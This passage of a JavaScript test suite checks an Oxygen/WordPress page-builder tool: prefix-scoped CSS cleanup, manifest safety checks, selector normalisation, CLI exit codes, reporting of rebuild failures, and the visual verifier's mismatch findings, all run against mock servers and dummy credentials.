      // Refused without --prefix (even with --dry-run, --force, and --force-prefix)
      await assert.rejects(() => cleanup.cleanup({ collection: 'brand', dryRun: true, cfg: dummyCfg, runAbility: mockRun }), /--collection requires --prefix/);
      await assert.rejects(() => cleanup.cleanup({ collection: 'brand', force: true, forcePrefix: true, cfg: dummyCfg, runAbility: mockRun }), /--collection requires --prefix/);

      // With --prefix: deletes ONLY brand-* inside collection "brand", preserving owner records
      const res = await cleanup.cleanup({ collection: 'brand', prefix: 'brand-', cfg: dummyCfg, runAbility: mockRun });
      assert.strictEqual(res.success, true);
      assert.deepStrictEqual(res.deleted_selector_names.sort(), ['@keyframes brand-fade', 'brand-hero']);
      assert.deepStrictEqual(res.deleted_variable_names, ['--brand-bg']);
      assert.deepStrictEqual(storeSels.map((s) => s.id).sort(), ['o-cls', 'o-kf']);
      assert.deepStrictEqual(storeVars.map((v) => v.id), ['o-v']);
    });

    await test('M5 regression: manifest deletes verify live record prefix & collection before deleting and skip/report foreign records', async () => {
      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };
      let storeSels = [
        { id: 'own-s', name: 'pg-hero', type: 'class', collection: 'pg' },
        { id: 'foreign-name', name: 'site-footer', type: 'class', collection: 'pg' },
        { id: 'foreign-kf', name: '@keyframes spin', type: 'custom', collection: 'pg' },
        { id: 'wrong-col', name: 'pg-other', type: 'class', collection: 'other-col' },
      ];
      let storeVars = [
        { id: 'own-v', cssVariableName: 'pg-color', collection: 'pg' },
        { id: 'foreign-v', cssVariableName: 'site-color', collection: 'pg' },
        { id: 'wrong-col-v', cssVariableName: 'pg-other-color', collection: 'other-col' },
      ];
      const mockRun = async (_cfg, ab, input) => {
        if (ab === 'oxygen/get-css-selectors') {
          let l = storeSels;
          if (input.collections) l = l.filter((s) => input.collections.includes(s.collection));
          if (input.ids) l = l.filter((s) => input.ids.includes(s.id));
          return { selectors: l };
        }
        if (ab === 'oxygen/get-css-variables') {
          let l = storeVars;
          if (input.collections) l = l.filter((v) => input.collections.includes(v.collection));
          if (input.ids) l = l.filter((v) => input.ids.includes(v.id));
          return { variables: l };
        }
        if (ab === 'oxygen/delete-css-selectors') {
          storeSels = storeSels.filter((s) => !input.ids.includes(s.id));
          return { success: true, deleted: input.ids };
        }
        if (ab === 'oxygen/delete-css-variables') {
          storeVars = storeVars.filter((v) => !input.ids.includes(v.id));
          return { success: true, deleted: input.ids };
        }
        throw new Error(`Unexpected ${ab}`);
      };

      const staleManifestPath = path.join(tmp, 'stale-manifest.json');
      fs.writeFileSync(
        staleManifestPath,
        JSON.stringify({
          prefix: 'pg-',
          collection: 'pg',
          variables_collection: 'pg',
          manifest: {
            prefix: 'pg-',
            collection: 'pg',
            variables_collection: 'pg',
            selectors: [
              { id: 'own-s', name: 'pg-hero' },
              { id: 'foreign-name', name: 'pg-renamed-on-site' },
              { id: 'foreign-kf', name: '@keyframes spin' },
              { id: 'wrong-col', name: 'pg-other' },
            ],
            variables: [
              { id: 'own-v', name: 'pg-color' },
              { id: 'foreign-v', name: 'pg-renamed-var' },
              { id: 'wrong-col-v', name: 'pg-other-color' },
            ],
          },
        }),
        'utf8'
      );

      const cl = await cleanup.cleanup({ manifestPath: staleManifestPath, cfg: dummyCfg, runAbility: mockRun });
      assert.strictEqual(cl.success, true);
      assert.deepStrictEqual(cl.deleted_selector_names, ['pg-hero']);
      assert.deepStrictEqual(cl.deleted_variable_names, ['--pg-color']);
      // All foreign / wrong-collection records MUST survive AND be reported as skipped
      assert.deepStrictEqual(storeSels.map((s) => s.id).sort(), ['foreign-kf', 'foreign-name', 'wrong-col']);
      assert.deepStrictEqual(storeVars.map((v) => v.id).sort(), ['foreign-v', 'wrong-col-v']);
      assert.strictEqual(cl.skipped_manifest_selectors.length, 3, `expected 3 skipped selectors: ${JSON.stringify(cl.skipped_manifest_selectors)}`);
      assert.strictEqual(cl.skipped_manifest_variables.length, 2, `expected 2 skipped variables: ${JSON.stringify(cl.skipped_manifest_variables)}`);

      // Rebuild pruneStaleSelectors via prevManifest (Default collection path) must also skip foreign live records
      const pruneRes = await build.pruneStaleSelectors(dummyCfg, {
        prefix: 'pg-',
        collection: 'Default',
        html: '<style>.pg-page{color:#111}</style><div class="pg-page">ok</div>',
        prevManifest: {
          collection: 'pg',
          selectors: [
            { id: 'foreign-name', name: 'pg-old' },
            { id: 'foreign-kf', name: '@keyframes spin' },
            { id: 'wrong-col', name: 'pg-other' },
          ],
        },
        runAbility: mockRun,
      });
      assert.deepStrictEqual(pruneRes.deletedIds, []);
      assert.strictEqual(pruneRes.skippedManifestSelectors.length, 3);
    });

    await test('M2 regression: unified selector normaliser matches &:is(.a,.b), &[k=\'v\'], &:hover>.x, hex escapes; uncertain nested rules kept conservatively', () => {
      // Unit checks for normalizeCssSelector
      assert.strictEqual(
        shared.normalizeCssSelector('.hx-card:is(.hx-a,.hx-b)'),
        shared.normalizeCssSelector('.hx-card:is( .hx-a , .hx-b )')
      );
      assert.strictEqual(
        shared.normalizeCssSelector(".hx-card[ data-k = 'v' ]"),
        shared.normalizeCssSelector('.hx-card[data-k="v"]')
      );
      assert.strictEqual(
        shared.normalizeCssSelector('.hx-card[data-k=v]'),
        shared.normalizeCssSelector('.hx-card[data-k="v"]')
      );
      assert.strictEqual(
        shared.normalizeCssSelector('.hx-card:hover>.hx-x'),
        shared.normalizeCssSelector('.hx-card:hover > .hx-x')
      );
      assert.strictEqual(
        shared.normalizeCssSelector('.hx-a\\3A b'),
        shared.normalizeCssSelector('.hx-a\\3a b')
      );

      const frag = `<style>
        .hx-card { padding: 12px; }
        .hx-card:is(.hx-a, .hx-b) { color: red; }
        .hx-card[data-k="v"] { color: blue; }
        .hx-card:hover > .hx-x { color: green; }
        .hx-card:nth-child(2n+1) { opacity: 0.9; }
        .hx-a { display: block; }
      </style><div class="hx-card hx-a" data-k="v"><span class="hx-x">x</span></div>`;

      const candidates = [
        {
          id: 'p1',
          name: 'hx-card',
          type: 'class',
          collection: 'hx',
          children: [
            { id: 'c-is', name: '&:is(.hx-a,.hx-b)', type: 'custom' },
            { id: 'c-attr', name: "&[data-k='v']", type: 'custom' },
            { id: 'c-comb', name: '&:hover>.hx-x', type: 'custom' },
            { id: 'c-nth', name: '&:nth-child(odd)', type: 'custom' },
            { id: 'c-weird', name: 'unusual-non-ampersand-child', type: 'custom' },
            { id: 'c-stale-simple', name: '&:hover .hx-deleted', type: 'custom' },
            { id: 'c-stale-is', name: '&:is(.hx-deleted-1, .hx-deleted-2)', type: 'custom' },
          ],
        },
        { id: 's-foreign-kf', name: '@keyframes spin', type: 'custom', collection: 'hx' },
      ];

      const { staleIds } = build.findStaleSelectorIds(candidates, frag, 'hx-');
      assert.deepStrictEqual(
        staleIds.sort(),
        ['c-stale-is', 'c-stale-simple'],
        `only provably stale children should be pruned; got ${JSON.stringify(staleIds)}`
      );
    });

    console.log('\n7. run.cjs exit codes, verify-crash state preservation, and missing-Playwright handling');

    await test('run.cjs exit codes (0/1/2/3) and post_id/url emitted even when verify crashes after build', async () => {
      assert.strictEqual(runner.exitCodeForVerdict('pass'), 0);
      assert.strictEqual(runner.exitCodeForVerdict('built'), 0);
      assert.strictEqual(runner.exitCodeForVerdict('fail'), 1);
      assert.strictEqual(runner.exitCodeForVerdict('inconclusive'), 2);
      assert.strictEqual(runner.exitCodeForVerdict('error'), 3);

      // CLI invalid args -> exit 3 (not 2)
      const badRun = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'run.cjs'), 'ref.html', '--prefix', 'lp-'], { encoding: 'utf8' });
      assert.strictEqual(badRun.status, 3, `expected exit 3 on CLI error, got ${badRun.status}`);

      // Post-build verify crash: runPipeline MUST preserve post_id and url with verdict: "error"
      const runOutDir = path.join(tmp, 'run-crash-out');
      fs.mkdirSync(runOutDir, { recursive: true });
      const { result } = await runner.runPipeline({
        input: refFile,
        prefix: 'rc-',
        title: 'Crash Test',
        outDir: runOutDir,
        breakpointsFile: null,
        mode: 'auto',
        patchFiles: [],
        skipConvert: false,
        status: 'publish',
        postType: 'page',
        widths: [1440],
        extraWidths: [],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 2.0,
        verify: true,
        pruneStale: true,
        cfg: { url: 'https://mock.test', user: 'u', password: 'p', insecure: false },
        runAbility: async () => ({ breakpoints: convert.DEFAULT_BREAKPOINTS }),
        convertFn: async () => ({
          report: {
            prefix: 'rc-',
            collection: 'rc',
            mode: 'preserve',
            breakpoint_remaps: [],
            non_native_notes: [],
            removed_active_content: [],
            local_assets: [],
          },
        }),
        buildFn: async () => ({
          success: true,
          post_id: 9876,
          url: 'https://mock.test/crash-test/',
          status: 'publish',
          prefix: 'rc-',
          collection: 'rc',
          warnings: [],
        }),
        verifyFn: async () => {
          throw new Error('Simulated Chromium launch crash');
        },
      });
      assert.strictEqual(result.verdict, 'error');
      assert.strictEqual(result.post_id, 9876);
      assert.strictEqual(result.url, 'https://mock.test/crash-test/');
      assert(result.error.includes('Simulated Chromium launch crash'));
      assert.strictEqual(runner.exitCodeForVerdict(result.verdict), 3);
    });

    await test('L1 regression: edit-post failure reports old+new content with old IDs & exits 3; failed fresh import reports empty draft post_id; rebuild applies --status and records real status', async () => {
      const l1Dir = path.join(tmp, 'l1-dir');
      fs.mkdirSync(l1Dir, { recursive: true });
      fs.writeFileSync(
        path.join(l1Dir, 'fragment.html'),
        '<style>.l1-page { color: #111; }</style><div class="l1-page" data-oxy-skill-prefix="l1-" data-oxy-skill-collection="l1">hi</div>',
        'utf8'
      );
      fs.writeFileSync(path.join(l1Dir, 'report.json'), JSON.stringify({ prefix: 'l1-', collection: 'l1', variables_collection: 'l1' }), 'utf8');

      const dummyCfg = { url: 'https://mock.test', user: 'u', password: 'p', insecure: false };
      const markedTree = {
        root: {
          id: 1,
          children: [
            {
              id: 21,
              data: {
                properties: {
                  settings: {
                    advanced: {
                      attributes: [
                        { name: 'data-oxy-skill-prefix', value: 'l1-' },
                        { name: 'data-oxy-skill-collection', value: 'l1' },
                      ],
                    },
                  },
                },
              },
            },
            { id: 22, data: { properties: {} } },
          ],
        },
      };

      // (a) Deleting old root children fails after successful import -> error + JSON say old and new content, list old IDs, exit 3
      const failEditRun = async (_cfg, ab) => {
        if (ab === 'oxygen/get-post-tree') return markedTree;
        if (ab === 'oxygen/html-to-page') return { success: true, inserted_element_ids: [99] };
        if (ab === 'oxygen/edit-post') throw new Error('edit-post 500');
        throw new Error(`Unexpected ${ab}`);
      };
      let err9a = null;
      try {
        await build.buildPage({ inputPath: l1Dir, postId: 55, status: 'publish', postType: 'page', pruneStale: true, cfg: dummyCfg, runAbility: failEditRun });
      } catch (e) {
        err9a = e;
      }
      assert(err9a, 'expected edit-post failure to throw');
      assert(/old and new content/i.test(err9a.message), `error must say page contains old and new content: ${err9a.message}`);
      assert(err9a.message.includes('21') && err9a.message.includes('22'), `error must list old element ids: ${err9a.message}`);
      assert.strictEqual(err9a.exitCode, 3);
      assert.deepStrictEqual(err9a.jsonOutput.old_element_ids, [21, 22]);
      assert(/old and new content/i.test(err9a.jsonOutput.note));

      // Through runPipeline: returns verdict: "error" (exit 3) with old_element_ids and old+new message
      const pipe9a = await runner.runPipeline({
        input: refFile,
        prefix: 'l1-',
        postId: 55,
        outDir: l1Dir,
        skipConvert: true,
        status: 'publish',
        postType: 'page',
        widths: [1440],
        extraWidths: [],
        verify: false,
        pruneStale: true,
        cfg: dummyCfg,
        runAbility: failEditRun,
      });
      assert.strictEqual(pipe9a.result.verdict, 'error');
      assert.strictEqual(runner.exitCodeForVerdict(pipe9a.result.verdict), 3);
      assert.deepStrictEqual(pipe9a.result.old_element_ids, [21, 22]);
      assert(/old and new content/i.test(pipe9a.result.error));

      // Also verify real CLI process exit code 3 + stdout JSON via mock HTTP abilities server
      const srv = http.createServer((req, res) => {
        const u = new URL(req.url, 'http://127.0.0.1');
        if (req.method === 'GET' && !u.pathname.endsWith('/run')) {
          const ab = u.pathname.replace(/^\/wp-json\/wp-abilities\/v1\/abilities\//, '');
          const readonly = ab === 'oxygen/get-post-tree';
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ name: ab, meta: { annotations: { readonly } } }));
          return;
        }
        if (u.pathname.includes('oxygen/get-post-tree/run')) {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify(markedTree));
          return;
        }
        if (u.pathname.includes('oxygen/html-to-page/run')) {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ success: true, inserted_element_ids: [99] }));
          return;
        }
        if (u.pathname.includes('oxygen/edit-post/run')) {
          res.writeHead(500, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ code: 'internal_error', message: 'simulated edit-post 500' }));
          return;
        }
        res.writeHead(404);
        res.end('{}');
      });
      await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
      const { port } = srv.address();
      try {
        const cli9a = await new Promise((resolve, reject) => {
          const child = spawn(
            process.execPath,
            [path.join(SCRIPTS_DIR, 'build.cjs'), l1Dir, '--post-id', '55'],
            {
              env: { ...process.env, OXY_URL: `http://127.0.0.1:${port}`, OXY_USER: 'u', OXY_APP_PASSWORD: 'p' },
              stdio: ['ignore', 'pipe', 'pipe'],
            }
          );
          let stdout = '';
          let stderr = '';
          child.stdout.on('data', (c) => { stdout += c; });
          child.stderr.on('data', (c) => { stderr += c; });
          child.on('error', reject);
          child.on('close', (code) => resolve({ status: code, stdout, stderr }));
        });
        assert.strictEqual(cli9a.status, 3, `build.cjs CLI must exit 3 on partial rebuild delete failure; got ${cli9a.status}; stderr=${cli9a.stderr}`);
        assert(/old and new content/i.test(cli9a.stderr), `stderr must state old and new content: ${cli9a.stderr}`);
        const parsed9a = JSON.parse(cli9a.stdout);
        assert.deepStrictEqual(parsed9a.old_element_ids, [21, 22]);
        assert(/old and new content/i.test(parsed9a.error));
      } finally {
        await new Promise((resolve) => srv.close(resolve));
      }

      // (b) Failed import into a freshly created post reports post_id and says it is an empty draft that can be deleted
      const failFreshRun = async (_cfg, ab) => {
        if (ab === 'oxygen/get-css-selectors') return { selectors: [] };
        if (ab === 'oxygen/get-css-variables') return { variables: [] };
        if (ab === 'oxygen/create-post') return { post_id: 777, status: 'draft', url: 'https://mock.test/?p=777' };
        if (ab === 'oxygen/html-to-page') throw new Error('import 500');
        throw new Error(`Unexpected ${ab}`);
      };
      let err9b = null;
      try {
        await build.buildPage({ inputPath: l1Dir, title: 'Fresh Fail', status: 'publish', postType: 'page', cfg: dummyCfg, runAbility: failFreshRun });
      } catch (e) {
        err9b = e;
      }
      assert(err9b, 'expected fresh import failure to throw');
      assert(err9b.message.includes('777') && /empty draft/i.test(err9b.message) && /deleted/i.test(err9b.message), `unexpected 9b message: ${err9b.message}`);
      assert.strictEqual(err9b.exitCode, 3);
      assert.strictEqual(err9b.jsonOutput.post_id, 777);
      assert.strictEqual(err9b.jsonOutput.empty_draft, true);

      // (c) --status draft on a rebuild MUST call change-post-status and record the post's real status in build.json
      const statusCalls = [];
      const buildJsonPath = path.join(l1Dir, 'build-9c.json');
      const res9c = await build.buildPage({
        inputPath: l1Dir,
        postId: 55,
        status: 'draft',
        postType: 'page',
        pruneStale: false,
        outPath: buildJsonPath,
        cfg: dummyCfg,
        runAbility: async (_cfg, ab, input) => {
          if (ab === 'oxygen/get-post-tree') return markedTree;
          if (ab === 'oxygen/html-to-page') return { success: true, inserted_element_ids: [99] };
          if (ab === 'oxygen/edit-post') return { success: true };
          if (ab === 'oxygen/change-post-status') {
            statusCalls.push(input);
            return { success: true, status: 'draft', url: 'https://mock.test/?p=55' };
          }
          if (ab === 'oxygen/get-css-selectors') return { selectors: [] };
          if (ab === 'oxygen/get-css-variables') return { variables: [] };
          throw new Error(`Unexpected ${ab}`);
        },
      });
      assert.strictEqual(statusCalls.length, 1, 'rebuild with --status draft must call oxygen/change-post-status');
      assert.deepStrictEqual(statusCalls[0], { post_id: 55, status: 'draft' });
      assert.strictEqual(res9c.status, 'draft');
      const saved9c = JSON.parse(fs.readFileSync(buildJsonPath, 'utf8'));
      assert.strictEqual(saved9c.status, 'draft');

      // And if change-post-status reports a different real status, build.json records the real status returned by the server
      const res9cReal = await build.buildPage({
        inputPath: l1Dir,
        postId: 55,
        status: 'publish',
        postType: 'page',
        pruneStale: false,
        outPath: buildJsonPath,
        cfg: dummyCfg,
        runAbility: async (_cfg, ab) => {
          if (ab === 'oxygen/get-post-tree') return markedTree;
          if (ab === 'oxygen/html-to-page') return { success: true, inserted_element_ids: [100] };
          if (ab === 'oxygen/edit-post') return { success: true };
          if (ab === 'oxygen/change-post-status') return { success: true, status: 'pending', url: 'https://mock.test/?p=55' };
          if (ab === 'oxygen/get-css-selectors') return { selectors: [] };
          if (ab === 'oxygen/get-css-variables') return { variables: [] };
          throw new Error(`Unexpected ${ab}`);
        },
      });
      assert.strictEqual(res9cReal.status, 'pending');
      assert.strictEqual(JSON.parse(fs.readFileSync(buildJsonPath, 'utf8')).status, 'pending');
    });

    await test('Standalone copy without Playwright: --help exits 0 and missing Playwright prints single-line error with no stack trace', () => {
      // Copy skills/oxygen-builder outside the repo (in /tmp) where no node_modules/playwright exists
      const isolated = makeTempDir('oxy-no-pw-');
      try {
        const dst = path.join(isolated, 'oxygen-builder');
        fs.cpSync(SKILL_DIR, dst, { recursive: true });
        const env = { ...process.env, NODE_PATH: '' };
        delete env.NODE_PATH;

        for (const script of ['run.cjs', 'convert.cjs', 'verify.cjs', 'build.cjs', 'cleanup.cjs', 'oxy.cjs']) {
          const h = spawnSync(process.execPath, [path.join(dst, 'scripts', script), '--help'], {
            cwd: isolated,
            env,
            encoding: 'utf8',
          });
          assert.strictEqual(h.status, 0, `${script} --help must exit 0 without Playwright; stderr: ${h.stderr}`);
        }

        // Running verify.cjs without Playwright must give a clean single-line error (no stack trace) and exit 3
        const dummyRef = writeHtml(isolated, 'a.html', '<html><body><p>A</p></body></html>');
        const vRun = spawnSync(process.execPath, [path.join(dst, 'scripts', 'verify.cjs'), dummyRef, dummyRef, '--offline'], {
          cwd: isolated,
          env,
          encoding: 'utf8',
        });
        assert.strictEqual(vRun.status, 3, `verify.cjs without Playwright should exit 3, got ${vRun.status}`);
        const errLines = vRun.stderr.trim().split(/\r?\n/).filter(Boolean);
        assert.strictEqual(errLines.length, 1, `expected single-line error (no stack trace), got:\n${vRun.stderr}`);
        assert(errLines[0].includes('Playwright is not installed') && errLines[0].includes('npm i playwright'));

        // Same for convert.cjs without Playwright
        const cRun = spawnSync(process.execPath, [path.join(dst, 'scripts', 'convert.cjs'), dummyRef, '--prefix', 'np-', '--offline'], {
          cwd: isolated,
          env,
          encoding: 'utf8',
        });
        assert.notStrictEqual(cRun.status, 0);
        const cErrLines = cRun.stderr.trim().split(/\r?\n/).filter(Boolean);
        assert.strictEqual(cErrLines.length, 1, `expected single-line error from convert.cjs, got:\n${cRun.stderr}`);
        assert(cErrLines[0].includes('Playwright is not installed'));

        // Standalone copy WITH NODE_PATH pointing to playwright works end-to-end outside the repo
        const envWithPw = { ...process.env, NODE_PATH: path.join(REPO_ROOT, 'node_modules') };
        const convOut = path.join(isolated, 'conv-out');
        const cOk = spawnSync(process.execPath, [path.join(dst, 'scripts', 'convert.cjs'), dummyRef, '--prefix', 'st-', '--out', convOut, '--offline'], {
          cwd: isolated,
          env: envWithPw,
          encoding: 'utf8',
        });
        assert.strictEqual(cOk.status, 0, `standalone convert.cjs failed: ${cOk.stderr}`);
        assert(fs.existsSync(path.join(convOut, 'fragment.html')));
        assert(fs.existsSync(path.join(convOut, 'report.json')));

        const vOk = spawnSync(process.execPath, [path.join(dst, 'scripts', 'verify.cjs'), dummyRef, dummyRef, '--widths', '1440', '--offline'], {
          cwd: isolated,
          env: envWithPw,
          encoding: 'utf8',
        });
        assert.strictEqual(vOk.status, 0, `standalone verify.cjs failed: ${vOk.stderr}`);
        assert.strictEqual(JSON.parse(vOk.stdout).verdict, 'pass');
      } finally {
        fs.rmSync(isolated, { recursive: true, force: true });
      }
    });

    console.log('\n8. Complete verifier finding-class coverage');

    const vRichHtml = (ov = {}) => `<!doctype html><html><head><meta charset="utf-8"><style>
      * { box-sizing: border-box; margin: 0; padding: 0; }
      body { font-family: Arial, sans-serif; color: #0f172a; background: #fff; padding: 24px; }
      section { padding: 16px 0; }
      h1 { font-size: ${ov.h1Size || '32px'}; font-weight: ${ov.h1Weight || '700'}; text-align: ${ov.h1Align || 'left'}; text-transform: ${ov.h1Transform || 'none'}; margin-bottom: 12px; }
      .panel { background: ${ov.panelBg || '#e2e8f0'}; padding: ${ov.panelPad || '16px'}; border: ${ov.panelBorder || '2px solid #334155'}; height: ${ov.panelHeight || '120px'}; }
      .grid { display: grid; grid-template-columns: ${ov.gridCols || 'repeat(3, 1fr)'}; gap: 12px; }
      .card { background: #cbd5e1; height: 60px; padding: 8px; }
      @media (max-width: ${ov.bp || 767}px) { .grid { grid-template-columns: 1fr; } }
      ${ov.extraCss || ''}
    </style></head><body>${ov.wrapOpen || '<main id="oxy-main"><div>'}
      <section>
        <h1 title="${ov.h1Title !== undefined ? ov.h1Title : 'Main Title'}" aria-label="${ov.h1Aria !== undefined ? ov.h1Aria : 'Hero Heading'}">Build Faster</h1>
        <p>${ov.longText || 'Our enterprise plan includes unlimited seats, priority support and a 99.9% uptime SLA for all regions.'}</p>
        <nav>
          <a href="#details">Details</a>
          ${ov.dropLink ? '' : '<a href="/docs">Docs</a>'}
        </nav>
      </section>
      ${ov.splitSection ? '</div><div>' : ''}
      <section ${ov.dropAnchor ? '' : 'id="details"'}>
        <div class="panel">${ov.panelText || 'Panel text'}</div>
        <div class="grid"><div class="card">A</div><div class="card">B</div><div class="card">C</div></div>
        ${ov.dropImg ? '' : `<img alt="${ov.alt !== undefined ? ov.alt : 'Team photo'}" title="${ov.imgTitle !== undefined ? ov.imgTitle : 'Photo'}" width="${ov.imgW !== undefined ? ov.imgW : 40}" height="40" style="${ov.imgStyle || ''}" src="${ov.imgSrc !== undefined ? ov.imgSrc : SVG_LOGO_BLUE}">`}
        ${ov.extraNode || ''}
      </section>
    ${ov.wrapClose || '</div></main>'}</body></html>`;

    const vRichRef = writeHtml(tmp, 'vr-ref.html', vRichHtml({ wrapOpen: '', wrapClose: '' }));

    await test('verify.cjs catches hidden img (display:none, visibility:hidden, zero width), missing_image, image_not_loaded, alt_mismatch', async () => {
      for (const [label, ov] of [
        ['display:none', { imgStyle: 'display:none' }],
        ['visibility:hidden', { imgStyle: 'visibility:hidden' }],
        ['zero-width', { imgW: 0 }],
      ]) {
        const f = writeHtml(tmp, `vr-hid-${label}.html`, vRichHtml(ov));
        const r = await verify.verifyPages({ reference: vRichRef, live: f, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
        assert.strictEqual(r.verdict, 'fail', `${label} hidden img must fail`);
        assert(r.findings.some((x) => x.kind === 'visibility_mismatch' && x.property === 'img.visibility'), `${label}: expected img.visibility finding`);
      }

      const fMissing = writeHtml(tmp, 'vr-miss-img.html', vRichHtml({ dropImg: true }));
      const rMiss = await verify.verifyPages({ reference: vRichRef, live: fMissing, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rMiss.verdict, 'fail');
      assert(rMiss.findings.some((x) => x.kind === 'missing_image'));

      const fBroken = writeHtml(tmp, 'vr-broken-img.html', vRichHtml({ imgSrc: 'img/does-not-exist.png' }));
      const rBroken = await verify.verifyPages({ reference: vRichRef, live: fBroken, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rBroken.verdict, 'fail');
      assert(rBroken.findings.some((x) => x.kind === 'image_not_loaded'));

      const fAlt = writeHtml(tmp, 'vr-alt.html', vRichHtml({ alt: 'IMAGE' }));
      const rAlt = await verify.verifyPages({ reference: vRichRef, live: fAlt, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rAlt.verdict, 'fail');
      assert(rAlt.findings.some((x) => x.kind === 'alt_mismatch' && x.severity === 'blocker'));
    });

    await test('verify.cjs reports changed title/aria-label as non-blocker a11y (verdict stays pass)', async () => {
      const fA11y = writeHtml(tmp, 'vr-a11y.html', vRichHtml({ h1Title: 'Other Title', h1Aria: 'Other Aria', imgTitle: 'Other Photo' }));
      const rA11y = await verify.verifyPages({ reference: vRichRef, live: fA11y, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rA11y.verdict, 'pass', `a11y title/aria-label diffs must be non-blocking: ${JSON.stringify(rA11y.findings)}`);
      assert(rA11y.summary.a11y >= 2);
      assert(rA11y.findings.some((x) => x.severity === 'a11y' && x.property === 'title'));
      assert(rA11y.findings.some((x) => x.severity === 'a11y' && x.property === 'aria-label'));
    });

    await test('verify.cjs catches extra_text, missing_link, dead #anchor, text visibility_mismatch, multi-section root, and long-text diff window', async () => {
      const fExtra = writeHtml(tmp, 'vr-extra.html', vRichHtml({ extraNode: '<p>Lorem ipsum TODO placeholder</p>' }));
      const rExtra = await verify.verifyPages({ reference: vRichRef, live: fExtra, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rExtra.verdict, 'fail');
      assert(rExtra.findings.some((x) => x.kind === 'extra_text' && x.severity === 'blocker'));
      assert.strictEqual(rExtra.summary.warnings, 0, 'unrelated extra_text must not trigger bogus breakpoint_shift warnings');

      const fMissLink = writeHtml(tmp, 'vr-miss-link.html', vRichHtml({ dropLink: true }));
      const rMissLink = await verify.verifyPages({ reference: vRichRef, live: fMissLink, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rMissLink.verdict, 'fail');
      assert(rMissLink.findings.some((x) => x.kind === 'missing_link'));

      const fDeadAnchor = writeHtml(tmp, 'vr-dead-anchor.html', vRichHtml({ dropAnchor: true }));
      const rDeadAnchor = await verify.verifyPages({ reference: vRichRef, live: fDeadAnchor, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rDeadAnchor.verdict, 'fail');
      assert(rDeadAnchor.findings.some((x) => x.kind === 'href_mismatch' && x.live.includes('missing target id')));

      const fVis = writeHtml(tmp, 'vr-vis.html', vRichHtml({ extraCss: '.panel { display: none; }' }));
      const rVis = await verify.verifyPages({ reference: vRichRef, live: fVis, widths: [1440], pixelThresholdPct: 100, heightThresholdPct: 100, hideSelectors: [], offline: true });
      assert.strictEqual(rVis.verdict, 'fail');
      assert(rVis.findings.some((x) => x.kind === 'visibility_mismatch' && x.property === 'display'));

      // Multi-section root + typo in section 2 must locate the text_mismatch instead of calling section 2 missing
      const fSplit = writeHtml(tmp, 'vr-split.html', vRichHtml({ splitSection: true, panelText: 'Changed Panel' }));
      const rSplit = await verify.verifyPages({ reference: vRichRef, live: fSplit, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rSplit.verdict, 'fail');
      const tm = rSplit.findings.find((x) => x.kind === 'text_mismatch' && x.ref === 'Panel text' && x.live === 'Changed Panel');
      assert(tm, `expected exact text_mismatch in section 2; got: ${JSON.stringify(rSplit.findings)}`);

      // Long-text diff window must reveal 99.9% vs 95.0% in compact output
      const fTypo = writeHtml(tmp, 'vr-typo.html', vRichHtml({
        longText: 'Our enterprise plan includes unlimited seats, priority support and a 95.0% uptime SLA for all regions.',
      }));
      const rTypo = await verify.verifyPages({ reference: vRichRef, live: fTypo, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rTypo.verdict, 'fail');
      const cTypo = verify.buildCompactVerdict(rTypo);
      const tf = cTypo.findings.find((x) => x.kind === 'text_mismatch');
      assert(tf && tf.ref.includes('99.9%') && tf.live.includes('95.0%'), `compact diff window must show differing part; got ${JSON.stringify(tf)}`);
    });

    await test('verify.cjs catches pixel_mismatch, height_mismatch, and all style_mismatch properties (bg, size, weight, align, transform, border, padding, grid)', async () => {
      const fStyles = writeHtml(tmp, 'vr-styles.html', vRichHtml({
        h1Size: '20px',
        h1Weight: '400',
        h1Align: 'center',
        h1Transform: 'uppercase',
        panelBg: '#1d4ed8',
        panelPad: '40px',
        panelBorder: '6px solid #dc2626',
        panelHeight: '900px',
        gridCols: 'repeat(2, 1fr)',
      }));
      const r = await verify.verifyPages({ reference: vRichRef, live: fStyles, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(r.verdict, 'fail');
      assert(r.summary.style_findings >= 8);
      assert(r.summary.first_failure, 'first_failure must be populated on fail');
      const props = new Set(r.findings.map((f) => `${f.kind}:${f.property}`));
      for (const expected of [
        'pixel_mismatch:pixels',
        'height_mismatch:height',
        'style_mismatch:background-color',
        'style_mismatch:font-size',
        'style_mismatch:font-weight',
        'style_mismatch:text-align',
        'style_mismatch:text-transform',
        'style_mismatch:border-top-width',
        'style_mismatch:padding-top',
        'style_mismatch:grid-template-columns',
      ]) {
        assert(props.has(expected), `missing expected finding ${expected}; got: ${[...props].join(', ')}`);
      }
      // Border color diff when border width matches
      const fBorderCol = writeHtml(tmp, 'vr-bcol.html', vRichHtml({ panelBorder: '2px solid #dc2626' }));
      const rBc = await verify.verifyPages({ reference: vRichRef, live: fBorderCol, widths: [1440], pixelThresholdPct: 100, heightThresholdPct: 100, hideSelectors: [], offline: true });
      assert(rBc.findings.some((f) => f.kind === 'style_mismatch' && f.property === 'border-top-color'));
    });

